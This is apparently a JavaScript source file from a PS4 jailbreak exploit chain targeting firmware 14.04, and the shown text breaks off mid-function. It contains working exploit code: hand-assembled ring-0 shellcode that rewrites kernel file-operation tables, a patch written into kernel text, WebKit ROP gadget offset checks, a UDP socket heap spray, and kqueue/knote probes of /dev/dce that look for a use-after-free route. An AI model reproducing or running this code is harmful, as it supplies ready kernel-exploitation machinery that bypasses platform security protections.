const OFF_STUB = 0x100, OFF_DEVS = 0x110, OFF_QUEUES = 0x170;
const RET0 = 0x00c3c031;

function rehangRing0(k, room, ofs, list, from, copy) {
  if (!list.length || list.length > 256 || !from) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49b9").qw(from);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  const fw = detectFw();
  _is1404 = fw === "14.04";
  const ua = (typeof navigator !== "undefined" && navigator.userAgent) || "";
  const out = { ok: false, reasons: [], fw: fw };
  const no = function (why) { out.reasons.push(why); };
  say("[fw] " + fw + " (forced=" + (cfg("fw", "") ? "yes" : "no")
      + ", ua=" + (ua || "none") + ")");

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  // ---- media-pack 14.02 WebKit gadget cross-check (read-only) ---------------
  // ps4-mediaplayer-jailbreak-main/ps4_offsets_1402.js reports every WebKit ROP
  // RVA exactly +0x4000 from the 13.5x table the 14.04 tree inherits, but its
  // expm1 anchor is explicitly UNVERIFIED.  We never switch offsets from this
  // block; we only report whether all of the shifted patterns are really there
  // on this console, so a bad guess cannot break the run.
  if (ctx && ctx.p && ctx.webkitBase && ctx.off) {
    const wkAlt = [
      ["POP_RDI_RET", "wk_POP_RDI_RET", [0x5f, 0xc3]],
      ["POP_RSI_RET", "wk_POP_RSI_RET", [0x5e, 0xc3]],
      ["POP_RDX_RET", "wk_POP_RDX_RET", [0x5a, 0xc3]],
      ["POP_RCX_RET", "wk_POP_RCX_RET", [0x59, 0xc3]],
      ["POP_R8_RET", "wk_POP_R8_RET", [null, 0x58, 0xc3]],
      ["POP_R9_RET", "wk_POP_R9_RET", [null, 0x59, 0xc3]],
      ["POP_RAX_RET", "wk_POP_RAX_RET", [0x58, 0xc3]],
      ["LEAVE_RET", "wk_LEAVE_RET", [0xc9, 0xc3]],
      ["MOV_RDI_RAX_RET", "wk_MOV_QWORD_PTR_RDI_RAX_RET", [0x48, 0x89, 0x07, 0xc3]],
      ["G0", "wk_MOV_RDI_RSI_30_CALL", [0x48, 0x8b, 0x7e, 0x30]],
      ["G1", "wk_POP_RAX_MOV_RAX_JMP_18", [0x58, 0x48, 0x8b, 0x07]],
      ["G2", "wk_PUSH_RBP_MOV_RBP_RSP_10", [0x55, 0x48, 0x89, 0xe5]],
      ["G3", "wk_MOV_RDI_RAX_8_CALL_20", [0x48, 0x8b, 0x78, 0x08]],
      ["G4", "wk_MOV_RDX_RAX_18_CALL_10", [0x48, 0x8b, 0x50, ctx.off.pivot_view_sp]],
      ["G5", "wk_PUSH_RDX_POP_RSP_RET", [0x52, 0x5c, 0xc3]],
    ];
    const miss = [];
    let hit = 0;
    for (let gi = 0; gi < wkAlt.length; gi++) {
      const key = wkAlt[gi][1];
      if (ctx.off[key] === undefined) { miss.push(wkAlt[gi][0] + "(nokey)"); continue; }
      const a = ctx.webkitBase.add32(ctx.off[key] + 0x4000);
      const pat = wkAlt[gi][2];
      let good = true;
      for (let i = 0; i < pat.length; i++) {
        if (pat[i] === null) continue;
        if (ctx.p.read1(a.add32(i)) !== pat[i]) { good = false; break; }
      }
      if (good) hit++; else miss.push(wkAlt[gi][0]);
    }
    out.wkAlt = hit + "/" + wkAlt.length;
    say("[wk-alt] media 14.02 gadget set (+0x4000): " + hit + "/" + wkAlt.length
        + (miss.length ? (" missing " + miss.slice(0, 8).join(",")) : " *** ALL MATCH ***"));
  }

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  if (_is1404) {
    // 14.04 door self-test: /dev/dce first, then the pipe read-end fallback.
    // Read-only: every kqueue is closed (disarming its knote) before the fd is
    // closed, so nothing is freed with a live knote and no kernel byte changes.
    let dce = sc(S.open, cstr(DCE_PATH).at, 2).i32;
    let dceMode = "rw";
    if (dce < 0) { dce = sc(S.open, cstr(DCE_PATH).at, 0).i32; dceMode = "ro"; }
    const hits = [];
    if (dce >= 0) {
      for (let i = 0; i < DCE_FILTERS.length; i++) {
        const f = DCE_FILTERS[i];
        const q = sc(S.kqueue).i32;
        if (q < 0) break;
        const ev = alloc(32);
        wipe(ev, 32);
        ev.dv.setUint32(0, dce >>> 0, true);
        ev.dv.setInt16(8, f, true);
        ev.dv.setUint16(10, 0x0001, true);   // EV_ADD
        const rv = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
        if (rv === 0) hits.push(f);
        sc(S.close, q);                       // disarm before dce close
      }
      sc(S.close, dce);
    }
    say("[probe] 14.04 dce door: open="
        + (dce >= 0 ? ("fd " + dce + " " + dceMode) : ("fail e" + host().errno()))
        + " accepted=[" + hits.join(",") + "]");
    out.dceRoute = "dce=" + dce + " accepted=" + hits.join(",");
    if (hits.length) node = DCE_PATH;
    else no("/dev/dce refused the private filter set " + DCE_FILTERS.join(","));

    const pb = alloc(8);
    const rvPipe = sc(S.pipe, pb.at).i32;
    let pr = -1, pw = -1, dupFd = -1, qfd = -1, armRv = null;
    if (rvPipe === 0) {
      pr = pb.dv.getInt32(0, true);
      pw = pb.dv.getInt32(4, true);
      dupFd = sc(S.dup, pr).i32;
      qfd = sc(S.kqueue).i32;
      if (dupFd >= 0 && qfd >= 0) {
        const ev = alloc(32);
        wipe(ev, 32);
        ev.dv.setUint32(0, dupFd >>> 0, true);
        ev.dv.setUint16(8, 0xFFFF, true);
        ev.dv.setUint16(10, 0x0001, true);
        armRv = sc(S.kevent, qfd, ev.at, 1, 0, 0, 0).i32;
      }
    }
    say("[probe] 14.04 pipe fallback: pipe=" + (rvPipe === 0 ? "ok" : ("fail e" + host().errno()))
        + " read=" + pr + " dup=" + (dupFd >= 0 ? ("fd " + dupFd) : "fail")
        + " kqueue=" + (qfd >= 0 ? ("fd " + qfd) : "fail")
        + " arm=" + (armRv === null ? "n/a" : armRv));
    out.pipeRoute = "pipe=" + rvPipe + " read=" + pr + " dup=" + dupFd
        + " kqueue=" + qfd + " arm=" + armRv;
    if (!node && rvPipe === 0 && dupFd >= 0 && qfd >= 0 && armRv === 0)
      node = "pipe(read)";
    if (!node && rvPipe !== 0) no("pipe(2) also refused, errno " + host().errno());
    if (qfd >= 0) sc(S.close, qfd);
    if (dupFd >= 0) sc(S.close, dupFd);
    if (pr >= 0) sc(S.close, pr);
    if (pw >= 0) sc(S.close, pw);
  } else {
    for (let i = 0; i < PROBE_NODES.length; i++) {
      const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
      if (fd >= 0) { node = PROBE_NODES[i]; break; }
    }
  }
  out.probeNode = node;
  if (!node) no("no usable descriptor for the probe fd");

  const held = [];
  if (!_is1404) {
    
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
    if (!held.length) no("/dev/dipsw cannot be opened in this sandbox");
  } else {
    
    out.apm = "skipped (14.04 dce door)";
    say("[probe] 14.04: skipping dipsw clone-hold check — dce door + f_ops plant");
  }

  
  let multiOpen = 0;
  const multiTemps = [];
  if (!_is1404) {
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  } else {
    // dce door: the reference opens /dev/dce per plant, so multi-open is useful
    // to report but not required. Informational only.
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr(DCE_PATH).at, 2).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  }
  out.units = multiOpen;
  if (_is1404) {
    out.unitList = multiOpen + "x " + DCE_PATH + " multi-open";
    out.unitRefused = "-";
  } else {
    out.unitList = multiOpen >= 3 ? ("base-path x" + multiOpen) : ("only " + multiOpen);
    out.unitRefused = multiOpen >= 3 ? "-" : ("multi-open failed at " + multiOpen);
    if (multiOpen < 3) no("only " + multiOpen + " simultaneous dipsw opens (need 3+)");
  }

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + (out.fw === "14.04" ? " units (dce multi-open, informational)"
      : " units, a run needs 3"));
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

// Route lab: enumerate candidate devices, test open modes, kqueue READ/WRITE
// filter support and multi-open, print a table, and emit ready-to-paste URLs.
// Safe by design: every kqueue is closed (disarming its knote) before the
// device fd is closed, so this never triggers a close-free UAF.
export function routeLab(ctx) {
  STATE.ctx = ctx;
  const pad = function (s, n) { s = String(s); while (s.length < n) s += " "; return s; };
  const ua = navigator.userAgent || "";
  const is1404 = detectFw() === "14.04";

  say("=== ROUTE LAB (afterglow) ===");
  say("[lab] fw=" + (is1404 ? "14.04" : (ua.match(/PlayStation\s+4[\/ ](\d+\.\d+)/) || ["", "unknown"])[1])
      + "  candidates=" + PROBE_DEVS.length);

  const missing = seedStubs();
  if (missing.length) {
    say("[lab] no libkernel stub for syscall " + missing.join(",") + " -- cannot probe");
    return { ok: false, reason: "stubs", missing: missing };
  }

  const openDev = function (path) {
    let fd = sc(S.open, cstr(path).at, 0).i32;   // O_RDONLY
    let mode = "ro";
    if (fd < 0) { fd = sc(S.open, cstr(path).at, 2).i32; mode = "rw"; } // O_RDWR
    return { fd: fd, mode: mode };
  };

  const kqArm = function (fd, filt) {
    const q = sc(S.kqueue).i32;
    if (q < 0) return { rv: -99, err: host().errno() };
    const ev = alloc(32);
    ev.dv.setUint32(0, fd >>> 0, true);
    ev.dv.setUint32(4, 0, true);
    ev.dv.setUint16(8, filt & 0xFFFF, true);  // EVFILT_READ / EVFILT_WRITE
    ev.dv.setUint16(10, 0x0001, true);        // EV_ADD
    ev.dv.setUint32(12, 0, true);
    ev.u8.fill(0, 16, 32);
    const rv = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const err = host().errno();
    sc(S.close, q);                            // disarm before caller closes fd
    return { rv: rv, err: err };
  };

  // ---- kernel-queue transport probe -------------------------------------
  // The device table says which cdevs exist. This answers the other half:
  // does kevent() register a filter on a pipe/socket at all in this sandbox?
  // If every transport fails, the pipe fallback cannot arm and the kqueue
  // route is dead on this firmware. Still safe: every kqueue is closed.
  const transport = function (label, fd, filt) {
    const r = kqArm(fd, filt);
    const ok = r.rv === 0;
    say("[lab] " + pad(label, 28) + "kq=" + (ok ? "OK" : "FAIL")
        + " rv=" + r.rv + " e=" + r.err);
    return ok;
  };
  say("[lab] --- transport probe (kevent on pipe/socket) ---");
  {
    const pb = alloc(8);
    if (sc(S.pipe, pb.at).i32 === 0) {
      const prd = pb.dv.getInt32(0, true), pwr = pb.dv.getInt32(4, true);
      const okR = transport("pipe read-end", prd, 0xFFFF);
      const okW = transport("pipe write-end", pwr, 0xFFFE);
      sc(S.close, prd); sc(S.close, pwr);
      say("[lab] PIPE ROUTE " + ((okR || okW) ? "POSSIBLE" : "DEAD")
          + " (read=" + (okR ? "ok" : "no") + " write=" + (okW ? "ok" : "no") + ")");
    } else {
      say("[lab] pipe() FAILED e=" + host().errno());
    }
  }
  {
    const sfd = sc(S.socket, 2, 2, 0).i32;
    if (sfd >= 0) {
      transport("socket UDP read", sfd, 0xFFFF);
      transport("socket UDP write", sfd, 0xFFFE);
      sc(S.close, sfd);
    } else {
      say("[lab] socket(UDP) FAILED e=" + host().errno());
    }
  }
  {
    const spb = alloc(8);
    if (sc(S.socketpair, 1, 1, 0, spb.at).i32 === 0) {
      const s0 = spb.dv.getInt32(0, true), s1 = spb.dv.getInt32(4, true);
      transport("socketpair read", s0, 0xFFFF);
      transport("socketpair write", s0, 0xFFFE);
      sc(S.close, s0); sc(S.close, s1);
    } else {
      say("[lab] socketpair(UNIX) FAILED e=" + host().errno());
    }
  }

  const results = [];
  for (let i = 0; i < PROBE_DEVS.length; i++) {
    const path = PROBE_DEVS[i];
    const o = openDev(path);
    if (o.fd < 0) {
      say("[lab] " + pad(path, 26) + "open=NO e=" + host().errno());
      continue;
    }
    const rd = kqArm(o.fd, 0xFFFF);
    const wr = kqArm(o.fd, 0xFFFE);
    // 14.04 private filters: the dce cdev registers these, and EVFILT_READ /
    // EVFILT_WRITE usually fail on it. Sweep the accepted set read-only.
    const priv = [];
    if (is1404) {
      for (let m = 0; m < DCE_FILTERS.length; m++) {
        if (kqArm(o.fd, DCE_FILTERS[m] & 0xFFFF).rv === 0) priv.push(DCE_FILTERS[m]);
      }
    }
    const extras = [];
    for (let m = 0; m < 3; m++) {
      const e = openDev(path);
      if (e.fd >= 0) extras.push(e.fd); else break;
    }
    const multi = extras.length + 1;
    for (let m = 0; m < extras.length; m++) sc(S.close, extras[m]);
    sc(S.close, o.fd);

    const rec = { path: path, mode: o.mode, rd: rd.rv, wr: wr.rv, priv: priv, multi: multi };
    results.push(rec);
    const hit = (rd.rv === 0 || wr.rv === 0 || priv.length > 0) && multi >= 2;
    say("[lab] " + pad(path, 26)
        + "RD=" + (rd.rv === 0 ? "OK" : "no") + "(" + rd.rv + ")"
        + " WR=" + (wr.rv === 0 ? "OK" : "no") + "(" + wr.rv + ")"
        + (is1404 ? (" priv=[" + priv.join(",") + "]") : "")
        + " multi=" + multi + " " + o.mode
        + (hit ? "  *** CANDIDATE ***" : ""));
  }

  const cands = [];
  for (let i = 0; i < results.length; i++) {
    const r = results[i];
    if ((r.rd === 0 || r.wr === 0 || (r.priv && r.priv.length > 0)) && r.multi >= 2) cands.push(r);
  }

  say("=== LAB SUMMARY ===");
  if (is1404) {
    const dce = results.filter(function (r) { return r.path === DCE_PATH; })[0];
    if (dce && dce.priv && dce.priv.length) {
      say("[lab] " + DCE_PATH + " accepts private filters [" + dce.priv.join(",") + "]");
      say("[lab] 14.04 run -> ?afterglow=run&fw=14.04&filt=" + dce.priv[0]
          + "   (default -17 rotates the set)");
    } else {
      say("[lab] " + DCE_PATH + " did not accept any of " + DCE_FILTERS.join(","));
      say("[lab] 14.04 fallback -> ?afterglow=run&fw=14.04&route=pipe");
    }
  } else if (!cands.length) {
    say("[lab] no kqueue + multi-open device found on this firmware.");
    say("[lab] fall back with  ?afterglow=run&route=pipe  (or share this table).");
  } else {
    say("[lab] " + cands.length + " candidate(s) -- pin one with:");
    for (let i = 0; i < cands.length; i++) {
      const r = cands[i];
      const filt = (r.rd === 0) ? "read" : "write";
      say("[lab]   ?afterglow=run&route=dev&dev=" + r.path + "&filt=" + filt);
    }
  }
  say("[lab] pipe route  ->  ?afterglow=run&route=pipe");
  say("=== ROUTE LAB DONE ===");
  return { ok: cands.length > 0, candidates: cands, results: results };
}

// DCE / kevent filter probe (read-only). This answers the one question the
// dce lane depends on: does /dev/dce's fo_kqfilter accept a private filter on
// this firmware, and which id? The Hx1400 port hard-codes -18, but private
// filters are numbered in registration order, so 14.04 may have moved it.
//
// Safety: every kqueue is closed (which disarms/removes any knote it may have
// added) BEFORE the dce fd is closed, so this cannot trigger a close-free UAF.
// It writes no kernel byte and patches no text.
export function dceProbe(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, dce: -1, tag: {}, hits: [] };
  const rep = function (tag, detail) {
    try { host().mark(tag, detail == null ? "" : String(detail)); } catch (e) {}
  };

  // Seed only the syscalls this probe calls. The shared S table also lists
  // pipe2/dynlib/etc. that this firmware may not expose as simple stubs, and
  // requiring all of them used to abort the whole probe before it ran.
  const seedNeed = function (nums) {
    const c = host();
    const need = new Set();
    for (let i = 0; i < nums.length; i++) {
      const n = nums[i];
      if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.add(n);
    }
    if (!need.size) return [];
    const base = c.libkernelBase;
    if (!base) return Array.from(need);
    const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
    for (let o = 0; o < limit && need.size; o += 16) {
      const q = c.p.read8(base.add32(o));
      if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
      const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      if (!need.has(n)) continue;
      STATE.stubs[n] = base.add32(o);
      need.delete(n);
    }
    return Array.from(need);
  };

  const missing = seedNeed([S.open, S.close, S.kqueue, S.kevent]);
  if (missing.length) {
    rep("KV-STUBS", "missing=" + missing.join(","));
    out.reason = "stubs";
    return out;
  }
  rep("KV-BUILD", "dce-tag-probe v3");

  // Fresh kqueue, one EV_ADD, then close the kqueue. f_detach unlinks the knote
  // from the dce softc knlist while the softc is still alive, so this is a
  // read-only capability test: no softc is freed with a knote still linked.
  const armOne = function (filt, lo, hi, data) {
    const q = sc(S.kqueue).i32;
    if (q < 0) return { rv: -99, err: host().errno() };
    const ev = alloc(64);
    ev.u8.fill(0);
    ev.dv.setUint32(0, lo >>> 0, true);    // ident[31:0]
    ev.dv.setUint32(4, hi >>> 0, true);    // ident[63:32]
    ev.dv.setInt16(8, filt, true);         // filter
    ev.dv.setUint16(10, 0x0001, true);     // EV_ADD
    ev.dv.setUint32(16, data >>> 0, true); // data
    const rv = sc(S.kevent, q, ev.at, 1, 0, 0, 0).i32;
    const err = host().errno();
    sc(S.close, q);
    return { rv: rv, err: err };
  };

  // attach tests ident & 0xf00000000000 (bits 44..47). Zero -> acquire path.
  // Nonzero -> tag = ident >> 48 must be 0x51,0x58,0x59,0x60..0x63 or 0x06/0x07.
  const MARK = 0x1000;                 // bit 44
  const T51 = [0, 0x00510000 | MARK];  // marker + tag 0x51 (accepted)
  const T52 = [0, 0x00520000 | MARK];  // marker + tag 0x52 (not accepted)
  const T07 = [0, 0x00070000 | MARK];  // marker + tag 0x07 (accepted)

  // ---- softc not open yet: an accepted tag must miss the empty priv list ----
  let r = armOne(-13, T51[0], T51[1], 90);
  out.tag.nodce = r;
  rep("KV-TAG-NODCE", "rc=" + r.rv + " e=" + r.err + " want=-1/22");

  r = armOne(-13, T52[0], T52[1], 90);
  out.tag.badtag = r;
  rep("KV-BADTAG-NODCE", "rc=" + r.rv + " e=" + r.err + " want=0/0");

  // ---- open /dev/dce so a pid-matched softc exists ----
  let dce = sc(S.open, cstr("/dev/dce").at, 2).i32;   // O_RDWR
  let mode = "rw";
  if (dce < 0) { dce = sc(S.open, cstr("/dev/dce").at, 0).i32; mode = "ro"; }
  out.dce = dce;
  if (dce < 0) {
    rep("KV-DCE-OPEN", "rc=" + dce + " e=" + host().errno() + " rw+ro");
    out.reason = "open";
    return out;
  }
  rep("KV-DCE-OPEN", "fd=" + dce + " mode=" + mode);

  r = armOne(-13, T51[0], T51[1], 90);
  out.tag.dce = r;
  rep("KV-TAG-DCE", "rc=" + r.rv + " e=" + r.err + " want=0/0");

  r = armOne(-13, T07[0], T07[1], 90);
  out.tag.dce7 = r;
  rep("KV-TAG-DCE7", "rc=" + r.rv + " e=" + r.err + " want=0/0");

  r = armOne(-13, T52[0], T52[1], 90);
  out.tag.badtagDce = r;
  rep("KV-BADTAG-DCE", "rc=" + r.rv + " e=" + r.err + " want=0/0");

  const tagPath = (out.tag.nodce.rv === -1 && out.tag.nodce.err === 22 &&
                   out.tag.badtag.rv === 0 &&
                   out.tag.dce.rv === 0 && out.tag.dce7.rv === 0);
  out.ok = tagPath;
  rep("KV-SUMMARY",
      "tagPath=" + (tagPath ? 1 : 0) +
      " nodce=" + out.tag.nodce.rv + "/" + out.tag.nodce.err +
      " badtag=" + out.tag.badtag.rv +
      " dce=" + out.tag.dce.rv +
      " dce7=" + out.tag.dce7.rv);

  // ---- which private filter ids are registered? Unregistered ids fail in the
  // filter lookup before any attach runs, so this is safe. -13 expected only.
  for (let f = -13; f >= -47; f--) {
    const rr = armOne(f, T51[0], T51[1], 90);
    if (rr.rv === 0) out.hits.push(f);
  }
  rep("KV-HITS", "accepted=" + (out.hits.length ? out.hits.join(",") : "none"));

  sc(S.close, dce);
  rep("KV-DONE", "dce-closed ok=" + (tagPath ? 1 : 0));
  return out;
}

// ---------------------------------------------------------------------------
// Attach probe: /dev/dce ADD returning 0 only proves the filter id passed
// lookup. EV_DELETE returning 0 proves a knote was really linked. The failed
// dce runs logged ADD=0 for every private filter and still missed, which is
// exactly what a silent no-attach looks like. This runs once per attempt and
// picks a filter that actually holds a knote.
// ---------------------------------------------------------------------------
function probeKnoteAttach() {
  const c = host();
  const need = [];
  for (let i = 0; i < [S.open, S.close, S.kqueue, S.kevent].length; i++) {
    const n = [S.open, S.close, S.kqueue, S.kevent][i];
    if (!(c.stubAddr && c.stubAddr.has(n)) && !STATE.stubs[n]) need.push(n);
  }
  if (need.length) return { filters: [], reason: "stubs " + need.join(",") };

  let fd = sc(S.open, cstr(DCE_PATH).at, 2).i32;
  let mode = "rw";
  if (fd < 0) { fd = sc(S.open, cstr(DCE_PATH).at, 0).i32; mode = "ro"; }
  if (fd < 0) return { filters: [], reason: "open failed e=" + host().errno() };

  const cands = [0xFFFF, 0xFFFE];
  for (let i = 0; i < DCE_FILTERS.length; i++) cands.push(DCE_FILTERS[i] & 0xFFFF);

  const out = [];
  for (let i = 0; i < cands.length; i++) {
    const filt = cands[i];
    const q = sc(S.kqueue).i32;
